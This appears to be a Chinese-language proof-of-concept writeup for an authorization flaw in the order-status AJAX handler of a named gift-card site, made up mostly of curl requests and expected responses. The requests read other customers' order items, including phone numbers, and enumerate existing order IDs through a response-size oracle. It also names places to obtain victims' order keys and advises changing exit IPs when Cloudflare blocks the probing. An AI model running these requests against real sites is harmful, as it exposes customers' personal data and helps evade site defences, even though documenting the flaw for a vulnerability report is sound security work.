# buycard.vip：/wp-admin/admin-ajax.php action=buycard_vp_customer_order_status
# 缺陷：授权 = 登录态 + 页内公开 nonce + order_key 三件套，但服务端完全不做 customer_id / 归属比对
#       ① 任意登录客户持他人订单 order_key → 跨账号读取交付明细
#       ② 同一 handler 兼作订单存在性预言机（无需 order_key 即可枚举他人在库订单号）
# 归类：unauthorized   severity: medium
# 泄露面：items[].name（常为「运营商 - 手机号」PII）/ status / product_type + order_state
#         不含 claim code / 兑换凭证字段
#
# ── 前置 ────────────────────────────────────────────────────────────────
# ① 一个真实登录 customer 会话（email-code → account/create 自助注册，邮箱需验证）
# ② 该会话 /my-account/ 页面内联 JS 的 buycardVP.nonce（页面公开，不是秘密）
# ③ 目标订单 order_key：格式 "wc_order_" + 16 位。来源：
#    - 支付网关下单响应 payment_url 里的 frontCallbackUrl 参数（明文携带）
#    - 订单通知邮件 / 浏览器历史 / Referer
# 出口：该类站 Cloudflare 前置，先 GET /wp-links-opml.php 期望 200 且约 143~186B；
#       403 "Attention Required" 或空 body = 出口被拦，本轮结论作废，换出口重来

T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
CJ=jar.txt

# ── 0) 会话自证 + 取 nonce ──────────────────────────────────────────────
curl -sk -b $CJ -c $CJ -A "$UA" "$T/my-account/" -o ma.html -w '%{http_code} %{size_download}\n'
# 期望 200 + 大页面（本类目标实测 ~29918B），页内 loggedIn:true / accountVerified:true
grep -o '"nonce":"[0-9a-f]\{6,12\}"' ma.html | head -1
# 形如 "nonce":"11ae82815b"  →  NONCE=11ae82815b
# 取不到时：改从 /checkout/ 或商品页取，buycardVP 对象同族，nonce 可复用

# ── 1) 归属反证：先证明目标单不是本会话的 ───────────────────────────────
curl -sk -b $CJ -A "$UA" \
  "$T/?x=1&rest_route=/wc/store/v1/order/<ORDER_ID>&key=<ORDER_KEY>&billing_email=<MY_EMAIL>&_envelope=1" \
  -w '\n%{http_code} %{size_download}\n'
# 期望 200 / ~135B
# {"code":"woocommerce_rest_invalid_billing_email","message":"Invalid billing email provided.","data":{"status":401}}
# 说明该单 billing email ≠ 本账号 → 排除「自有单」，后面的读取才算越权
# 注：这一步不能省。若这里返回完整订单 JSON，说明单是你自己的，主判据不成立

# ── 2) ★主判据：跨账号读交付明细 ───────────────────────────────────────
curl -sk -b $CJ -A "$UA" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "action=buycard_vp_customer_order_status&nonce=$NONCE&wc_order_id=<ORDER_ID>&order_key=<ORDER_KEY>" \
  "$T/wp-admin/admin-ajax.php" -w '\n%{http_code} %{size_download}\n'
# 期望 200 / ~181B
# {"success":true,"data":{"items":[{"id":<item_id>,"name":"DITO - +63xxxxxxxxx","status":"pending",
#   "product_type":"mobile_recharge"}],"all_done":true,"order_state":"terminal",
#   "polling_allowed":false,"next":15}}
# 判据核心：同一订单，Store API 以「email 不匹配」拒绝，admin-ajax 却放行 → 授权模型不一致

# ── 3) 订单存在性预言机（同一 handler，只改 wc_order_id / order_key）────
# 3a) id 在库但非本会话，key 缺失 / 错误 / 截断 / 去前缀 / 改大小写 / 数组型 → 全部 520
curl -sk -b $CJ -A "$UA" -H 'X-Requested-With: XMLHttpRequest' \
  --data "action=buycard_vp_customer_order_status&nonce=$NONCE&wc_order_id=<ORDER_ID>" \
  "$T/wp-admin/admin-ajax.php" -o /dev/null -w '%{http_code} %{size_download}\n'
# 期望 520 / ~7339B  text/html  "520: Web server is returning an unknown error"（CF 合成，独立 cf-ray）
# 3b) id 不存在 → 200 / ~54B
curl -sk -b $CJ -A "$UA" -H 'X-Requested-With: XMLHttpRequest' \
  --data "action=buycard_vp_customer_order_status&nonce=$NONCE&wc_order_id=999999" \
  "$T/wp-admin/admin-ajax.php" -w '\n%{http_code} %{size_download}\n'
# 期望 {"success":false,"data":{"message":"Order not found"}}
# ⇒ 两态字节/状态码互斥：54B = id 不存在；520/7339B = 在库但 key 不匹配且非本会话
#   任何登录客户无需 order_key 即可逐个试出他人在库订单号（枚举面）

# ── 4) 自有单不校验 key（反证授权模型是「key 门」而非「归属门」）───────
curl -sk -b $CJ -A "$UA" -H 'X-Requested-With: XMLHttpRequest' \
  --data "action=buycard_vp_customer_order_status&nonce=$NONCE&wc_order_id=<MY_ORDER_ID>&order_key=wc_order_GARBAGE0000" \
  "$T/wp-admin/admin-ajax.php" -w '\n%{http_code} %{size_download}\n'
# 期望 200 / ~181B，items[] 与不带 key 完全一致
# ⇒ handler 逻辑：own order 直接返回；他人 order 只比 order_key；全程没有 customer_id 比对

# ── 判据速查 ───────────────────────────────────────────────────────────
#   200 / ~181B + success:true + items[]  → 读到交付明细（跨账号成立）
#   200 / ~54B  "Order not found"         → id 不存在
#   520 / ~7339B CF 520 页                → id 在库但非本会话（或本会话但 key 错）
#   200 / ~29~31KB HTML "Invalid order."  → 该站 /my-account/view-order/ 有归属校验（对照组）
#
# ── 影响边界（写报告必须带上，避免过度定级）────────────────────────────
#   · 只泄露 items[] 的 name/status/product_type 与 order_state；不含 claim code / 兑换凭证
#   · 未支付单与 Cancelled 单 items 为空 / 零卡码，拿不到货
#   · 读明细依赖 order_key：order_key 本身需另一条明文外发通道兑现
#     （payment_url 的 frontCallbackUrl 参数）；预言机方向（枚举在库订单号）不需要 key
#   · 故定 medium：PII + 交付进度泄露 + 枚举面，不是直接发卡
#
# ── 失败常见原因 ───────────────────────────────────────────────────────
#   · 403 "Attention Required" / body 是 challenge 页 → 出口被 CF 拦，全部阴性作废
#   · 200 但 {"success":false,"data":{"message":"..."}} 非 "Order not found"
#     → nonce 过期（重取页面）或 action 名不对
#   · 全部 520 → 先用一个已知在库的自有单校准；自有单也 520 说明 nonce/会话失效
#   · order_key 少一位 / 大小写错 → 对他人单表现为 520 而非明确报错，极易误判成「不存在」
#   · 站点升级后 handler 改名 → 在 /my-account/ 与商品页 JS 里 grep 'buycard_vp_' 找同族 action
#
# ── 同类实现识别（可移植判据）──────────────────────────────────────────
#   WP 站自研 admin-ajax 订单轮询/状态查询 handler 常见三种错法：
#     ① 只查登录态（wp_get_current_user）不看归属 —— 最严重
#     ② 看归属但把客户端可控的 (wc_order_id + order_key) 当唯一授权 —— 本条
#     ③ 归属判断放在 key 校验之后 —— 形成存在性预言机
#   固定验证顺序：自有单 + 假 key（测 key 是否真校验）
#                 → 他人单 + 真 key（测归属）
#                 → 他人单 + 假 key（测报错形态能否当 oracle）